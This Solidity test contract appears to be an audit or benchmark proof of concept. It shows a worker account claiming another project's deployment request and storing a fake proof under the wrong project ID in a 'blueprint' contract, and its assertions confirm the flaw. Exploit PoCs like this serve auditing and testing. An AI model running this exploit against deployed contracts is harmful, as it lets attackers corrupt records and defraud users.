// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_23_L10_r1 is ExhibitHarness {
    function _setupProject(address user, bytes32 pid) internal returns (bytes32 requestID) {
        vm.prank(user);
        requestID = blueprint.createProjectIDAndDeploymentRequest(
            pid, "proposal", "https://server.example.com"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address userA = makeAddr("userA");
        address userB = makeAddr("userB");
        address attacker = makeAddr("attackerWorker");
        _attacker(attacker);

        bytes32 pidA = keccak256("projectA");
        bytes32 pidB = keccak256("projectB");

        bytes32 requestID_A = _setupProject(userA, pidA);
        bytes32 requestID_B = _setupProject(userB, pidB);

        // requestID_A is Issued; attacker picks it up under the WRONG project (pidB)
        vm.prank(attacker);
        bool picked = blueprint.submitDeploymentRequest(pidB, requestID_A);
        assertTrue(picked, "pickup under wrong project failed");

        // Now submit proof of deployment under the wrong project
        bytes memory data = abi.encodeWithSelector(
            blueprint.submitProofOfDeployment.selector, pidB, requestID_A, "fake-proof-base64"
        );
        bool ok = _bypass("submitProofForWrongProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Assert the false association was recorded
        (, uint8 status,) = _status(requestID_A);
        assertEq(uint256(status), uint256(5), "status not GeneratedProof"); // Status.GeneratedProof = 5
        assertEq(
            blueprint.getDeploymentProof(requestID_A),
            "fake-proof-base64",
            "proof not stored under mismatched project association"
        );
    }

    function _status(bytes32 requestID) internal view returns (Status, uint8, address) {
        // helper to fetch status enum via public mapping
        (Status s, address w) = blueprint.requestDeploymentStatus(requestID);
        return (s, uint8(s), w);
    }
}
